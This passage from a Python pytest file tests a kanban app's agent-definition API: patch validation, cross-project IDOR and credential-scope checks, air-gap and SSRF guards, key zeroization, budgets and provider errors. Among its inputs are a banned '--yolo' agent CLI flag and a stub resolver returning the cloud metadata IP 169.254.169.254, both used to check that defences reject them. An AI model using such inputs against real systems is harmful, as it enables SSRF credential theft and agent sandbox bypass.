            "display_name": "Patch Target",
            "harness_kind": "cli_pipe",
            "cli_binary_allowlist_id": "agy",
            "cli_args": ["-p"],
        },
    )
    assert agent_resp.status_code == 201, agent_resp.text
    agent_id = agent_resp.json()["id"]

    # 2. Patch with invalid mcp tool rejected
    patch_bad_tool = await client.patch(
        f"/api/v1/agent-definitions/{agent_id}",
        json={"mcp_allowed_tools": ["search_tickets", "write_code"]},
    )
    assert patch_bad_tool.status_code == 422, patch_bad_tool.text
    assert patch_bad_tool.json()["code"] == "HARNESS_FIELDS_INVALID"

    # 3. Patch with invalid binary allowlist ID rejected
    patch_bad_bin = await client.patch(
        f"/api/v1/agent-definitions/{agent_id}",
        json={"cli_binary_allowlist_id": "python3"},
    )
    assert patch_bad_bin.status_code == 422, patch_bad_bin.text
    assert patch_bad_bin.json()["code"] == "CLI_BINARY_NOT_ALLOWLISTED"

    # 4. Patch with instructions > 65536 bytes rejected
    patch_big_inst = await client.patch(
        f"/api/v1/agent-definitions/{agent_id}",
        json={"system_instructions_md": "x" * 65537},
    )
    assert patch_big_inst.status_code == 422, patch_big_inst.text
    assert patch_big_inst.json()["code"] == "CLI_ARGS_INVALID"

    # 5. Patch cli_pipe with banned flag rejected
    patch_banned = await client.patch(
        f"/api/v1/agent-definitions/{agent_id}",
        json={"cli_args": ["--yolo"]},
    )
    assert patch_banned.status_code == 422, patch_banned.text
    assert patch_banned.json()["code"] == "BANNED_CLI_FLAG"

    # 6. Patch cli_pipe fields cleanly
    patch_cli = await client.patch(
        f"/api/v1/agent-definitions/{agent_id}",
        json={
            "cli_binary_allowlist_id": "codex",
            "cli_args": ["exec", "-s", "read-only", "-"],
            "repo_access_mode": "ro_vfs_mount",
            "mcp_allowed_tools": ["read_ticket", "read_doc"],
            "system_instructions_md": "# Instructions\n\nBe helpful.",
            "timeout_ms": 150000,
        },
    )
    assert patch_cli.status_code == 200, patch_cli.text
    body_cli = patch_cli.json()
    assert body_cli["cli_binary_allowlist_id"] == "codex"
    assert body_cli["cli_args"] == ["exec", "-s", "read-only", "-"]
    assert body_cli["repo_access_mode"] == "ro_vfs_mount"
    assert body_cli["mcp_allowed_tools"] == ["read_ticket", "read_doc"]
    assert "Be helpful" in body_cli["system_instructions_md"]
    assert body_cli["timeout_ms"] == 150000

    # 7. Create and patch in_app_sdk agent
    sdk_resp = await client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/agent-definitions",
        json={
            "slug": "patch-sdk",
            "display_name": "Patch SDK",
            "harness_kind": "in_app_sdk",
            "provider_kind": "openai",
            "model_id": "gpt-4o",
        },
    )
    assert sdk_resp.status_code == 201, sdk_resp.text
    sdk_id = sdk_resp.json()["id"]

    patch_sdk = await client.patch(
        f"/api/v1/agent-definitions/{sdk_id}",
        json={"provider_kind": "gemini", "model_id": "gemini-2.5-flash"},
    )
    assert patch_sdk.status_code == 200, patch_sdk.text
    assert patch_sdk.json()["provider_kind"] == "gemini"
    assert patch_sdk.json()["model_id"] == "gemini-2.5-flash"

    # 8. Create and patch remote_runner agent
    remote_resp = await client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/agent-definitions",
        json={
            "slug": "patch-remote",
            "display_name": "Patch Remote",
            "harness_kind": "remote_runner",
            "remote_runner_pool_slug": "pool-init",
        },
    )
    assert remote_resp.status_code == 201, remote_resp.text
    remote_id = remote_resp.json()["id"]

    patch_remote = await client.patch(
        f"/api/v1/agent-definitions/{remote_id}",
        json={"remote_runner_pool_slug": "pool-updated"},
    )
    assert patch_remote.status_code == 200, patch_remote.text
    assert patch_remote.json()["remote_runner_pool_slug"] == "pool-updated"

    # 9. Surrogate character rejected in patch via schema model validation
    with pytest.raises(ProblemException) as exc_patch_surr:
        AgentDefinitionPatch(system_instructions_md="hello \ud800 world")
    assert exc_patch_surr.value.code == "CLI_ARGS_INVALID"


@pytest.mark.asyncio
async def test_agent_definition_service_coverage_branches(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
) -> None:
    """Exercise verify_workspace current and list_all with project_id filter."""
    admin = await make_user("service-cov-admin", workspace_role="WORKSPACE_ADMIN")
    pctx = PrincipalContext(
        principal_id=admin.id,
        workspace_id=api_env.workspace_id,
        token_scopes=("workspace:read", "workspace:write"),
        aal_level=2,
    )
    await AgentDefinitionService.verify_workspace(api_env.seed, pctx, "current")
    target_proj_id = uuid.uuid4()
    res = await AgentDefinitionService.list_definitions(
        api_env.seed, pctx, "current", project_id=target_proj_id
    )
    assert res == []


def _b64_key(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).decode("ascii").rstrip("=")


@pytest.fixture
def validation_kek_env(monkeypatch: pytest.MonkeyPatch) -> None:
    """Configure test master KEK material for AIProviderConfig envelope encryption."""
    monkeypatch.delenv("KANBAN_KEYRING_FILE", raising=False)
    monkeypatch.setenv("KANBAN_MASTER_KEK", _b64_key(b"k" * 32))
    monkeypatch.setenv("KANBAN_AUTH_PEPPER", _b64_key(b"p" * 32))
    monkeypatch.setenv("KANBAN_SESSION_HMAC_KEY", _b64_key(b"s" * 32))
    monkeypatch.setenv("KANBAN_MASTER_KEK_KID", "test-kid-1")


async def _enroll_aal2_for_user(api_env: ApiEnv, user: SeededUser) -> PrincipalContext:
    """Enroll confirmed TOTP factor and return AAL2 PrincipalContext."""
    await api_env.seed.execute(
        text("SELECT kb_auth.totp_enroll(:p_id, :blob, :dek, 'test-kid-1')"),
        {
            "p_id": user.id,
            "blob": b"\x01" + b"\x00" * 28,
            "dek": b"\x01" + b"\x00" * 44,
        },
    )
    res = await api_env.seed.execute(
        text("SELECT id FROM kb_auth.totp_get_pending(:p_id)"),
        {"p_id": user.id},
    )
    p_row = res.mappings().first()
    if p_row:
        await api_env.seed.execute(
            text("SELECT kb_auth.totp_confirm(:p_fid, 100)"),
            {"p_fid": p_row["id"]},
        )
    await api_env.seed.commit()
    return PrincipalContext(
        principal_id=user.id,
        workspace_id=user.workspace_id,
        aal_level=2,
    )


async def _as_aal2(api_env: ApiEnv, user: SeededUser) -> httpx.AsyncClient:
    """Ensure user has active TOTP enrolled, switch resolver to AAL2, and return client."""
    st = (
        (
            await api_env.seed.execute(
                text("SELECT has_active_totp FROM kb_auth.mfa_status(:p_id)"),
                {"p_id": user.id},
            )
        )
        .mappings()
        .first()
    )
    if not (st and st["has_active_totp"]):
        api_env.resolver.principal = await _enroll_aal2_for_user(api_env, user)
    else:
        api_env.resolver.principal = PrincipalContext(
            principal_id=user.id,
            workspace_id=user.workspace_id,
            aal_level=2,
        )
    return api_env.client


@pytest.mark.asyncio
async def test_kan557_cross_project_idor_and_credential_boundary(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    make_project: Callable[..., Awaitable[uuid.UUID]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Cross-project IDOR, read-only credential, and CredentialBoundary checks on both routes."""
    del validation_kek_env
    ws_admin = await make_user("idor_ws_admin", workspace_role="WORKSPACE_ADMIN")
    admin_a = await make_user("idor_admin_a", workspace_role="WORKSPACE_MEMBER")
    admin_b = await make_user("idor_admin_b", workspace_role="WORKSPACE_MEMBER")

    proj_a = await make_project("PRJA", created_by=admin_a, roles={admin_a: "PROJECT_ADMIN"})
    proj_b = await make_project(
        "PRJB",
        created_by=admin_b,
        roles={admin_b: "PROJECT_ADMIN", admin_a: "MEMBER"},
    )

    del as_principal
    await _as_aal2(api_env, ws_admin)
    resp_b = await api_env.client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/agent-definitions",
        json={
            "slug": "proj-b-agent",
            "display_name": "Project B Agent",
            "project_id": str(proj_b),
            "harness_kind": "cli_pipe",
            "cli_binary_allowlist_id": "agy",
            "cli_args": ["-p"],
        },
    )
    assert resp_b.status_code == 201, resp_b.text
    agent_b_id = resp_b.json()["id"]

    # 1. PROJECT_ADMIN of Project A (MEMBER of Project B) cannot validate Project B agent
    await _as_aal2(api_env, admin_a)
    resp_idor_std = await api_env.client.post(f"/api/v1/agent-definitions/{agent_b_id}:validate")
    assert resp_idor_std.status_code == 403
    assert resp_idor_std.json()["code"] == "INSUFFICIENT_CAPABILITY"

    # Even with AAL2 on admin route, Project A admin cannot validate Project B agent
    resp_idor_admin = await api_env.client.post(
        f"/api/v1/admin/agent-definitions/{agent_b_id}:validate"
    )
    assert resp_idor_admin.status_code == 403
    assert resp_idor_admin.json()["code"] == "INSUFFICIENT_CAPABILITY"

    # 2. Read-only caller cannot validate
    api_env.resolver.principal = PrincipalContext(
        principal_id=ws_admin.id,
        workspace_id=api_env.workspace_id,
        aal_level=2,
        read_only=True,
    )
    resp_ro = await api_env.client.post(f"/api/v1/agent-definitions/{agent_b_id}:validate")
    assert resp_ro.status_code == 403
    assert resp_ro.json()["code"] == "READ_ONLY_CREDENTIAL"

    # 3. CredentialBoundary project allowlist mismatch rejected
    # (RLS hides as 404; Python guard enforces 403)
    api_env.resolver.principal = PrincipalContext(
        principal_id=ws_admin.id,
        workspace_id=api_env.workspace_id,
        aal_level=2,
        credential_boundary=CredentialBoundary(
            scope_tier="project",
            surface="agent",
            workspace_allowlist=frozenset({api_env.workspace_id}),
            project_allowlist=frozenset({proj_a}),
        ),
    )
    resp_cb_proj = await api_env.client.post(f"/api/v1/agent-definitions/{agent_b_id}:validate")
    assert resp_cb_proj.status_code in (403, 404)

    # Also verify Python-level guards directly when row is fetched
    ad_router_mod = importlib.import_module("kanban.api.v1.agent_definitions")
    with pytest.raises(ProblemException) as exc_cb:
        await ad_router_mod._authorize_validation_caller(  # noqa: SLF001
            api_env.seed,
            api_env.resolver.principal,
            SimpleNamespace(workspace_id=api_env.workspace_id, project_id=proj_b),
        )
    assert exc_cb.value.code == "CREDENTIAL_SCOPE_VIOLATION"

    # Cross-workspace agent row triggers 404 not_found()
    with pytest.raises(ProblemException) as exc_ws_mismatch:
        await ad_router_mod._authorize_validation_caller(  # noqa: SLF001
            api_env.seed,
            api_env.resolver.principal,
            SimpleNamespace(workspace_id=uuid.uuid4(), project_id=proj_a),
        )
    assert exc_ws_mismatch.value.status == 404

    # 4. x-kb-scope-workspace mismatch with CredentialBoundary workspace_allowlist rejected
    other_ws = uuid.uuid4()
    api_env.resolver.principal = PrincipalContext(
        principal_id=ws_admin.id,
        workspace_id=api_env.workspace_id,
        aal_level=2,
        user_access_hash=b"h" * 32,
        credential_boundary=CredentialBoundary(
            scope_tier="workspace",
            surface="admin",
            workspace_allowlist=frozenset({api_env.workspace_id}),
            has_aal2_provenance=True,
        ),
    )
    resp_cb_ws = await api_env.client.post(
        f"/api/v1/agent-definitions/{agent_b_id}:validate",
        headers={"x-kb-scope-workspace": str(other_ws)},
    )
    assert resp_cb_ws.status_code == 403
    assert resp_cb_ws.json()["code"] == "CREDENTIAL_SCOPE_VIOLATION"

    # 5. x-kb-scope-workspace with valid workspace slug succeeds (reaches validation)
    ws_slug = (
        await api_env.seed.execute(
            text("SELECT slug FROM workspaces WHERE id = :wid"),
            {"wid": api_env.workspace_id},
        )
    ).scalar_one()
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001

    class _StubLegacyService:
        async def validate(self, *_args: object, **_kwargs: object) -> dict[str, object]:
            return {
                "valid": True,
                "exit_code": 0,
                "status": "ok",
                "command": "validate-tool-call",
                "latency_ms": 1.0,
                "tokens_in": 10,
                "tokens_out": 5,
                "rendered_context": "ctx",
                "tool_trace": "Calls: 1; Tools: kanban_validation_ping",
                "report_text": "ok",
                "tool_calls_count": 1,
                "canary_verified": True,
                "session_killed_cleanly": True,
            }

    asgi_app.state.agent_validation_service = _StubLegacyService()
    try:
        resp_slug = await api_env.client.post(
            f"/api/v1/agent-definitions/{agent_b_id}:validate",
            headers={"x-kb-scope-workspace": str(ws_slug)},
        )
        assert resp_slug.status_code == 200
        assert resp_slug.json()["canary_verified"] is True
    finally:
        asgi_app.state.agent_validation_service = None


@pytest.mark.asyncio
async def test_kan557_db_lock_free_phase_isolation(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Verify Phase 1 DB session closes strictly before Phase 2 provider execution begins."""
    del validation_kek_env
    ws_admin = await make_user("phase_iso_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    prov_resp = await api_env.client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/ai-providers",
        json={
            "provider_kind": "fixture",
            "display_name": "Fixture Canary",
            "model_allowlist": ["fixture-echo-v1"],
            "is_enabled": True,
        },
    )
    assert prov_resp.status_code == 201, prov_resp.text

    ag_resp = await api_env.client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/agent-definitions",
        json={
            "slug": "fixture-sdk-agent",
            "display_name": "Fixture SDK Agent",
            "harness_kind": "in_app_sdk",
            "provider_kind": "fixture",
            "model_id": "fixture-echo-v1",
            "timeout_ms": 5000,
        },
    )
    assert ag_resp.status_code == 201, ag_resp.text
    agent_id = ag_resp.json()["id"]

    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    val_svc_mod = importlib.import_module("agent.validation.service")
    fixtures_mod = importlib.import_module("agent.testing.fixtures")
    session_events: list[str] = []
    original_sf = asgi_app.state.session_factory

    class _TrackingSessionFactory:
        def __init__(self, inner: Any) -> None:  # noqa: ANN401
            self._inner = inner

        @contextlib.asynccontextmanager
        async def session(self, ctx: object) -> AsyncIterator[AsyncSession]:
            session_events.append("enter")
            try:
                async with self._inner.session(ctx) as sess:
                    yield sess
            finally:
                session_events.append("exit")

    class _PhaseTrackingProvider:
        def __init__(self, inner: Any) -> None:  # noqa: ANN401
            self._inner = inner

        async def probe_tool_call(self, req: object) -> object:
            session_events.append("phase2_probe")
            return await self._inner.probe_tool_call(req)

    def _tracking_provider_factory(
        _cfg: object, _key_ba: bytearray | None, _timeout_ms: int
    ) -> object:
        return _PhaseTrackingProvider(
            fixtures_mod.FixtureLLMProvider("tests/fixtures/ai/canary_ping_ok.yaml")
        )

    asgi_app.state.session_factory = _TrackingSessionFactory(original_sf)
    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=_tracking_provider_factory
    )
    try:
        resp_phase = await api_env.client.post(f"/api/v1/agent-definitions/{agent_id}:validate")
        assert resp_phase.status_code == 200, resp_phase.text
        body = resp_phase.json()
        assert body["valid"] is True
        assert body["canary_verified"] is True
        assert body["tool_calls_count"] == 1
        assert body["session_killed_cleanly"] is True
        assert body["command"] == "validate-tool-call"
        assert session_events == ["enter", "exit", "enter", "exit", "phase2_probe"]
    finally:
        asgi_app.state.session_factory = original_sf
        asgi_app.state.agent_validation_service = None


async def _verify_agen_and_acm_overrides(
    api_env: ApiEnv,
    asgi_app: Any,  # noqa: ANN401
    original_sf: Any,  # noqa: ANN401
    override_rls_ctx: object,
    agent_id: str,
) -> None:
    # 1. Async generator override receiving injected request and principal
    async def _override_agen(request: object, principal: object) -> AsyncIterator[AsyncSession]:
        assert request is not None
        assert principal is not None
        async with original_sf.session(override_rls_ctx) as sess:
            yield sess

    asgi_app.dependency_overrides[get_rls_session] = _override_agen
    try:
        resp_agen = await api_env.client.post(f"/api/v1/agent-definitions/{agent_id}:validate")
        assert resp_agen.status_code == 200
        assert resp_agen.json()["valid"] is True
        resp_agen_404 = await api_env.client.post(
            f"/api/v1/agent-definitions/{uuid.uuid4()}:validate"
        )
        assert resp_agen_404.status_code == 404
    finally:
        asgi_app.dependency_overrides.pop(get_rls_session, None)

    # 2. Async context manager override + exception propagation
    @contextlib.asynccontextmanager
    async def _override_acm() -> AsyncIterator[AsyncSession]:
        async with original_sf.session(override_rls_ctx) as sess:
            yield sess

    asgi_app.dependency_overrides[get_rls_session] = _override_acm
    try:
        resp_acm = await api_env.client.post(f"/api/v1/agent-definitions/{agent_id}:validate")
        assert resp_acm.status_code == 200
        assert resp_acm.json()["valid"] is True
        resp_acm_404 = await api_env.client.post(
            f"/api/v1/agent-definitions/{uuid.uuid4()}:validate"
        )
        assert resp_acm_404.status_code == 404
    finally:
        asgi_app.dependency_overrides.pop(get_rls_session, None)


@pytest.mark.asyncio
async def test_kan557_dependency_override_modes_and_error_paths(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Verify Depends(get_rls_session) override modes, error propagation, and missing factory."""
    del validation_kek_env
    ws_admin = await make_user("override_ws_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    await api_env.client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/ai-providers",
        json={
            "provider_kind": "fixture",
            "display_name": "Fixture Override Canary",
            "model_allowlist": ["fixture-echo-v1"],
            "is_enabled": True,
        },
    )
    ag_resp = await api_env.client.post(
        f"/api/v1/workspaces/{api_env.workspace_id}/agent-definitions",
        json={
            "slug": "override-sdk-agent",
            "display_name": "Override SDK Agent",
            "harness_kind": "in_app_sdk",
            "provider_kind": "fixture",
            "model_id": "fixture-echo-v1",
            "timeout_ms": 5000,
        },
    )
    assert ag_resp.status_code == 201, ag_resp.text
    agent_id = ag_resp.json()["id"]

    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    original_sf = asgi_app.state.session_factory
    rls_ctx_mod = importlib.import_module("database.session")
    override_rls_ctx = rls_ctx_mod.RLSContext(
        principal_id=ws_admin.id,
        workspace_id=api_env.workspace_id,
        token_scopes=("admin:write",),
        aal_level=2,
    )
    await _verify_agen_and_acm_overrides(api_env, asgi_app, original_sf, override_rls_ctx, agent_id)

    # 3. Awaitable and synchronous plain override modes using bound RLS session
    async with original_sf.session(override_rls_ctx) as bound_sess:
        typed_bound_sess: AsyncSession = bound_sess

        async def _override_awaitable() -> AsyncSession:
            return typed_bound_sess

        asgi_app.dependency_overrides[get_rls_session] = _override_awaitable
        try:
            resp_aw = await api_env.client.post(f"/api/v1/agent-definitions/{agent_id}:validate")
            assert resp_aw.status_code == 200
        finally:
            asgi_app.dependency_overrides.pop(get_rls_session, None)

        asgi_app.dependency_overrides[get_rls_session] = lambda: bound_sess
        try:
            resp_sync = await api_env.client.post(f"/api/v1/agent-definitions/{agent_id}:validate")
            assert resp_sync.status_code == 200
        finally:
            asgi_app.dependency_overrides.pop(get_rls_session, None)

    # 4. Missing app.state.session_factory raises RuntimeError
    ad_router_mod = importlib.import_module("kanban.api.v1.agent_definitions")
    asgi_app.state.session_factory = None
    try:
        fake_req = SimpleNamespace(app=asgi_app, headers={})
        with pytest.raises(RuntimeError, match="session_factory"):
            async with ad_router_mod._open_rls_session(  # noqa: SLF001
                fake_req, api_env.resolver.principal
            ):
                pass
    finally:
        asgi_app.state.session_factory = original_sf


async def _seed_policy_test_env(
    api_env: ApiEnv,
    wid: uuid.UUID,
) -> dict[str, str]:
    """Create cloud/local providers and agents for KAN-557 guard tests."""
    prov_gem = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers",
        json={
            "provider_kind": "gemini",
            "display_name": "Gemini Guard Test",
            "model_allowlist": ["gemini-2.5-flash"],
            "api_key": "AIzaSyGuardSecretKey1234567890",
            "is_enabled": True,
        },
    )
    assert prov_gem.status_code == 201, prov_gem.text

    prov_ol = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers",
        json={
            "provider_kind": "ollama",
            "display_name": "Ollama Guard Test",
            "base_url": "http://ollama.internal:11434",
            "model_allowlist": ["qwen2.5-coder:7b"],
            "settings": {"num_ctx": 4096, "allowed_ollama_cidrs": ["127.0.0.0/8", "10.0.0.0/8"]},
            "is_enabled": True,
        },
    )
    assert prov_ol.status_code == 201, prov_ol.text

    prov_oa = await api_env.client.post(
        f"/api/v1/workspaces/{wid}/ai-providers",
        json={
            "provider_kind": "openai",
            "display_name": "OpenAI Guard Test",
            "model_allowlist": ["gpt-4o-mini"],
            "api_key": "sk-proj-SecretTestKey1234567890",
            "is_enabled": True,
        },
    )
    assert prov_oa.status_code == 201, prov_oa.text

    specs = {
        "ag_gem": ("guard-gemini", "gemini", "gemini-2.5-flash"),
        "ag_unlisted": ("guard-unlisted-model", "gemini", "gemini-2.5-pro"),
        "ag_ol": ("guard-ollama", "ollama", "qwen2.5-coder:7b"),
        "ag_oa": ("guard-openai", "openai", "gpt-4o-mini"),
    }
    ids: dict[str, str] = {"gem_prov_id": prov_gem.json()["id"]}
    for key, (slug, prov, model) in specs.items():
        resp = await api_env.client.post(
            f"/api/v1/workspaces/{wid}/agent-definitions",
            json={
                "slug": slug,
                "display_name": slug,
                "harness_kind": "in_app_sdk",
                "provider_kind": prov,
                "model_id": model,
                "timeout_ms": 15000,
            },
        )
        assert resp.status_code == 201, resp.text
        ids[key] = resp.json()["id"]
    return ids


@pytest.mark.asyncio
async def test_kan557_policy_ssrf_and_airgap_guards(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    monkeypatch: pytest.MonkeyPatch,
    validation_kek_env: None,
) -> None:
    """Test Phase 1 allowlist, air-gap, and SSRF pinning guards."""
    del validation_kek_env
    ws_admin = await make_user("policy_ws_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    val_svc_mod = importlib.import_module("agent.validation.service")
    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    ids = await _seed_policy_test_env(api_env, wid)

    # 1. MODEL_NOT_ALLOWLISTED
    res_model = await api_env.client.post(
        f"/api/v1/agent-definitions/{ids['ag_unlisted']}:validate"
    )
    assert res_model.status_code == 200
    assert res_model.json()["error_code"] == "MODEL_NOT_ALLOWLISTED"
    assert res_model.json()["status"] == "policy_violation"

    # 2. AIR_GAP_EGRESS_DENIED (DB setting and env fallback)
    await api_env.seed.execute(
        text("UPDATE workspace_settings SET air_gap_mode = true WHERE workspace_id = :wid"),
        {"wid": wid},
    )
    await api_env.seed.commit()
    res_air = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_gem']}:validate")
    assert res_air.json()["error_code"] == "AIR_GAP_EGRESS_DENIED"
    await api_env.seed.execute(
        text("UPDATE workspace_settings SET air_gap_mode = false WHERE workspace_id = :wid"),
        {"wid": wid},
    )
    await api_env.seed.commit()

    monkeypatch.setenv("KANBAN_AIR_GAP_MODE", "true")
    res_env_air = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_gem']}:validate")
    assert res_env_air.json()["error_code"] == "AIR_GAP_EGRESS_DENIED"
    monkeypatch.delenv("KANBAN_AIR_GAP_MODE", raising=False)

    # 3. SSRF / Metadata pinning failure for Ollama
    async def _metadata_resolver(_host: str, _port: int) -> list[str]:
        return ["169.254.169.254"]

    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        resolver=_metadata_resolver
    )
    try:
        res_ssrf = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_ol']}:validate")
        assert res_ssrf.json()["error_code"] == "OLLAMA_METADATA_DENIED"
    finally:
        asgi_app.state.agent_validation_service = None


@pytest.mark.asyncio
async def test_kan557_key_zeroization_and_budget_reserve_settle_release(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Test API key bytearray zeroization and budget reserve/settle/release/exceeded."""
    del validation_kek_env
    ws_admin = await make_user("budget_ws_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    val_svc_mod = importlib.import_module("agent.validation.service")
    base_mod = importlib.import_module("agent.providers.base")
    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    ids = await _seed_policy_test_env(api_env, wid)

    observed_bufs: list[bytearray] = []

    class _NoCallProvider:
        async def probe_tool_call(self, _req: object) -> object:
            return base_mod.ToolProbeResult(
                tool_calls=(),
                aborted_early=False,
                ttft_ms=3.0,
                total_latency_ms=5.0,
                prompt_tokens=20,
                completion_tokens=10,
                raw_content="I refuse to call tools",
                done_reason="stop",
            )

    def _capture_key_factory(_cfg: object, key_ba: bytearray | None, _timeout: int) -> object:
        if key_ba is not None:
            observed_bufs.append(key_ba)
        return _NoCallProvider()

    await api_env.client.put(
        f"/api/v1/workspaces/{wid}/ai-providers/budgets",
        json={"provider_config_id": ids["gem_prov_id"], "period_kind": "daily", "token_cap": 1000},
    )
    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=_capture_key_factory
    )
    try:
        res_no_tool = await api_env.client.post(
            f"/api/v1/agent-definitions/{ids['ag_gem']}:validate"
        )
        j = res_no_tool.json()
        assert j["error_code"] == "TOOL_NOT_CALLED"
        assert "AIza" not in j["report_text"]
        assert len(observed_bufs) == 1
        assert len(observed_bufs[0]) == 0
    finally:
        asgi_app.state.agent_validation_service = None

    ledgers = (
        await api_env.client.get(
            f"/api/v1/workspaces/{wid}/ai-providers/budgets",
            params={"provider_config_id": ids["gem_prov_id"]},
        )
    ).json()
    assert ledgers[0]["tokens_reserved"] == 0
    assert ledgers[0]["tokens_used"] == 30

    class _InstantTimeoutProvider:
        async def probe_tool_call(self, _req: object) -> object:
            msg = "probe timed out"
            raise TimeoutError(msg)

    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=lambda _c, _k, _t: _InstantTimeoutProvider()
    )
    try:
        res_to = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_gem']}:validate")
        assert res_to.json()["error_code"] == "TIMEOUT"
        assert res_to.json()["session_killed_cleanly"] is False
    finally:
        asgi_app.state.agent_validation_service = None

    await api_env.client.put(
        f"/api/v1/workspaces/{wid}/ai-providers/budgets",
        json={"provider_config_id": ids["gem_prov_id"], "period_kind": "daily", "token_cap": 100},
    )
    res_budget = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_gem']}:validate")
    assert res_budget.json()["error_code"] == "AI_BUDGET_EXCEEDED"


@pytest.mark.asyncio
async def test_kan557_probe_provider_error_outcomes(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    as_principal: Callable[..., httpx.AsyncClient],
    validation_kek_env: None,
) -> None:
    """Test TOOL_CALLING_UNSUPPORTED, WRONG_TOOL_CALLED, and runtime crashes."""
    del validation_kek_env
    ws_admin = await make_user("probe_err_admin", workspace_role="WORKSPACE_ADMIN")
    del as_principal
    await _as_aal2(api_env, ws_admin)

    val_svc_mod = importlib.import_module("agent.validation.service")
    errors_mod = importlib.import_module("agent.providers.errors")
    base_mod = importlib.import_module("agent.providers.base")
    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001
    ids = await _seed_policy_test_env(api_env, wid)

    class _UnsupportedToolProvider:
        async def probe_tool_call(self, _req: object) -> object:
            msg = "Model does not support tools"
            raise errors_mod.ProviderPolicyError(msg, code="TOOL_CALLING_UNSUPPORTED")

    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=lambda _c, _k, _t: _UnsupportedToolProvider()
    )
    try:
        res_unsup = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_oa']}:validate")
        assert res_unsup.json()["error_code"] == "TOOL_CALLING_UNSUPPORTED"
        assert "tool-capable" in res_unsup.json()["remediation_hint"]
    finally:
        asgi_app.state.agent_validation_service = None

    class _WrongToolProvider:
        async def probe_tool_call(self, _req: object) -> object:
            return base_mod.ToolProbeResult(
                tool_calls=(base_mod.EmittedToolCall(id="1", name="search_tickets", arguments={}),),
                aborted_early=True,
                ttft_ms=2.0,
                total_latency_ms=4.0,
                prompt_tokens=15,
                completion_tokens=5,
                done_reason="tool_calls",
            )

    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=lambda _c, _k, _t: _WrongToolProvider()
    )
    try:
        res_wrong = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_oa']}:validate")
        assert res_wrong.json()["error_code"] == "WRONG_TOOL_CALLED"
        assert "Calls: 1; Tools: search_tickets" in res_wrong.json()["tool_trace"]
    finally:
        asgi_app.state.agent_validation_service = None

    class _CrashProvider:
        async def probe_tool_call(self, _req: object) -> object:
            msg = "socket reset"
            raise RuntimeError(msg)

    asgi_app.state.agent_validation_service = val_svc_mod.AgentValidationService(
        provider_factory=lambda _c, _k, _t: _CrashProvider()
    )
    try:
        res_crash = await api_env.client.post(f"/api/v1/agent-definitions/{ids['ag_oa']}:validate")
        assert res_crash.json()["error_code"] == "RUNTIMEERROR"
    finally:
        asgi_app.state.agent_validation_service = None


@pytest.mark.asyncio
async def test_kan557_harness_and_sandbox_guards(
    api_env: ApiEnv,
    make_user: Callable[..., Awaitable[SeededUser]],
    validation_kek_env: None,
) -> None:
    """Test SANDBOX_UNAVAILABLE_IN_STANDALONE, UNSUPPORTED_HARNESS, and BANNED_CLI_FLAG."""
    del validation_kek_env
    ws_admin = await make_user("harness_guard_admin", workspace_role="WORKSPACE_ADMIN")
    val_svc_mod = importlib.import_module("agent.validation.service")
    rls_ctx_mod = importlib.import_module("database.session")
    wid = api_env.workspace_id
    asgi_app: Any = api_env.client._transport.app  # type: ignore[attr-defined]  # noqa: SLF001

    class _SandboxFailHarness:
        async def run(self, *_a: object, **_kw: object) -> bytes:
            raise SandboxUnavailableError

    admin_rls_ctx = rls_ctx_mod.RLSContext(
        principal_id=ws_admin.id, workspace_id=wid, token_scopes=("admin:write",), aal_level=2
    )

    @contextlib.asynccontextmanager
